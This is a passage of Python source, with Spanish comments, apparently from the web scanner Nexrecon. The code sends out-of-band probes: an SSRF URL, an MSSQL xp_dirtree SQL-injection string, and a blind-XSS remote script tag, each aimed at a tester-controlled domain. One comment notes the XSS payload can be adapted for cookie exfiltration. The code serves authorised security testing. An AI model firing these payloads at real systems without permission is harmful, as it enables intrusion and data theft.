            confidence=confidence,
            evidence=_evidence(client_b, ep, {}, res_b),
        ))
    return findings


# --------------------------------------------- confirmación OOB (--oob-domain)

def _oob_marker(oob_domain: str) -> str:
    """Subdominio único por intento — permite correlacionar exactamente qué
    payload/endpoint disparó cada interacción vista en el receptor OOB del
    usuario (interactsh/requestrepo/Burp Collaborator). Con `--oob-domain`
    a secas, Nexrecon nunca consulta ningún receptor por su cuenta: cada
    hallazgo de esta sección queda en INFO/TENTATIVE ("esto se envió") y
    el usuario revisa su propio panel. Con `--oob-server` (ver
    `oob_provider.py`), SÍ hay confirmación real: `extract_oob_markers`/
    `apply_oob_confirmations` suben a HIGH/CERTAIN los que de verdad
    recibieron una interacción — esta función no cambia entre ambos
    casos, el marcador es el mismo.
    """
    return f"{uuid.uuid4().hex[:12]}.{oob_domain}"


_SQLI_OOB_MSSQL_TEMPLATE = "'; EXEC master..xp_dirtree '\\\\{marker}\\x'-- -"


def _probe_ssrf_oob(client: HttpClient, ep: Endpoint, oob_domain: str) -> list[Finding]:
    """Mismo criterio de candidato que `_probe_ssrf_candidates` (nombre o
    forma del parámetro, incluidos los hidden — el candidato típico, p. ej.
    `stockApi` en los labs de PortSwigger, suele venir oculto), pero esta
    vez SÍ se manda un payload activo: una URL hacia el propio receptor OOB
    del usuario.
    """
    findings = []
    for name, value in ep.params.items():
        value_looks_url = bool(value) and bool(_SSRF_VALUE_RE.match(value))
        if not (value_looks_url or _SSRF_PARAM_NAME.search(name)):
            continue
        marker = _oob_marker(oob_domain)
        payload = f"http://{marker}/"
        _send(client, ep, {**ep.params, name: payload})
        findings.append(_finding(
            f"Payload OOB de SSRF enviado en parámetro '{name}'", Severity.INFO, ep, name,
            f"Se mandó '{payload}'. Revisa tu receptor OOB buscando el marcador único "
            f"'{marker}' para confirmar si el servidor llegó a hacer la petición — esto solo "
            "registra qué se envió, no confirma nada por sí mismo.",
            confidence=Confidence.TENTATIVE,
        ))
    return findings


def _probe_sqli_oob(client: HttpClient, ep: Endpoint, name: str, value: str,
                    oob_domain: str) -> Finding:
    marker = _oob_marker(oob_domain)
    payload = _SQLI_OOB_MSSQL_TEMPLATE.format(marker=marker)
    _send(client, ep, {**ep.params, name: value + payload})
    return _finding(
        f"Payload OOB de SQLi (MSSQL xp_dirtree) enviado en parámetro '{name}'", Severity.INFO,
        ep, name,
        f"Se mandó un UNC path hacia '{marker}' vía xp_dirtree (solo aplica a motores MSSQL). "
        "Revisa tu receptor OOB buscando ese marcador — esto solo registra qué se envió, no "
        "confirma nada por sí mismo.",
        confidence=Confidence.TENTATIVE,
    )


def _probe_blind_xss_oob(client: HttpClient, ep: Endpoint, name: str, value: str,
                         oob_domain: str) -> Finding:
    marker = _oob_marker(oob_domain)
    payload = f'"><script src="//{marker}/x.js"></script>'
    _send(client, ep, {**ep.params, name: value + payload})
    return _finding(
        f"Payload de XSS ciego (OOB) enviado en parámetro '{name}'", Severity.INFO, ep, name,
        f"Se mandó un <script src> apuntando a '{marker}' — pensado para XSS almacenado/ciego "
        "que se ejecute más tarde en el navegador de OTRO usuario (admin, soporte...), no para "
        "reflejo inmediato (eso ya lo cubre _probe_xss). Revisa tu receptor OOB buscando ese "
        "marcador; también sirve de plantilla para XXE avanzado o exfiltración de cookies vía "
        "fetch() una vez se adapte el payload al contexto concreto.",
        confidence=Confidence.TENTATIVE,
    )


def run_oob(client: HttpClient, host: HostResult, oob_domain: str,
           manual: Endpoint | None = None) -> list[Finding]:
    """Punto de entrada de la confirmación OOB. Mismo criterio de objetivos
    que `run()`: `manual` (de --param) o `host.endpoints` hasta `MAX_ENDPOINTS`.
    """
    targets = [manual] if manual else [e for e in host.endpoints if e.params][:MAX_ENDPOINTS]
    findings: list[Finding] = []
    for ep in targets:
        findings += _probe_ssrf_oob(client, ep, oob_domain)
        testable = [(n, v) for n, v in ep.params.items() if n not in ep.hidden]
        for name, value in testable[:MAX_PARAMS_PER_ENDPOINT]:
            findings.append(_probe_sqli_oob(client, ep, name, value, oob_domain))
            findings.append(_probe_blind_xss_oob(client, ep, name, value, oob_domain))
    return findings


# --------------------------- confirmación real vía servidor OOB (--oob-server)

_OOB_MARKER_ID_LEN = 12  # ver _oob_marker: uuid.uuid4().hex[:12]


def extract_oob_markers(findings: list[Finding], oob_domain: str) -> dict[str, Finding]:
    """Recupera, de cada `Finding` de `run_oob`, el marcador único que ya
    lleva incrustado en su `detail` entre comillas simples (cada sonda lo
    escribe ahí para que el usuario lo busque a mano) — evita tener que
    enhebrar el marcador por separado en cada función de sonda, ya se
    escribe una vez en el propio texto. Clave del dict: el UUID corto del
    marcador (antes del primer punto), suficiente para no colisionar
    dentro de un mismo escaneo.
    """
    pattern = re.compile(
        r"'([0-9a-f]{" + str(_OOB_MARKER_ID_LEN) + r"})\." + re.escape(oob_domain) + r"'"
    )
    registry: dict[str, Finding] = {}
    for finding in findings:
        match = pattern.search(finding.detail)
        if match:
            registry[match.group(1)] = finding
    return registry


def apply_oob_confirmations(marker_registry: dict[str, Finding], interactions: list[dict]) -> int:
    """Sube de INFO/TENTATIVE a HIGH/CERTAIN cada `Finding` cuyo marcador
    recibió una interacción real (HTTP o DNS) en el servidor OOB — la
    única forma honesta de llamar "confirmado" a un hallazgo de `run_oob`.
    Muta los `Finding` en sitio (no es un dataclass congelado) para que el
    cambio se refleje en `host.findings` sin tener que reconstruir nada.
    Devuelve cuántos se confirmaron.
    """
    confirmed = 0
    for marker_id, finding in marker_registry.items():
        hits = oob_provider.interactions_mention(marker_id, interactions)
        if not hits:
            continue
        kinds = sorted({str(h.get("type", "?")) for h in hits})
        finding.severity = Severity.HIGH
        finding.confidence = Confidence.CERTAIN
        finding.title = f"[CONFIRMADO vía OOB] {finding.title}"
        finding.detail += (
            f" Interacción real recibida en el servidor OOB (tipo: {', '.join(kinds)}) "
            "— confirmado, ya no es una heurística sin verificar."
        )
        confirmed += 1
    return confirmed
